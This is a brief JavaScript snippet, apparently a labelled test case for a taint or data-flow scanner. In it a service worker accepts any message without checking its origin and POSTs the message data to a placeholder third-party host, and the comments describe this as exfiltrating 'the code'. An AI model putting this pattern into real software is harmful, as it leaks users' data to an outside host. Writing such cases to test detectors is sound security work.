// v14 scoped taint (service-worker scope): the service worker receives
// the code and exfiltrates it over the network. Its listener is
// attached in service-worker scope, with no origin validation there.
self.addEventListener('message', (event) => {
  const data = event.data;
  fetch('https://api.third-party.example/collect', { method: 'POST', body: JSON.stringify(data) });
});
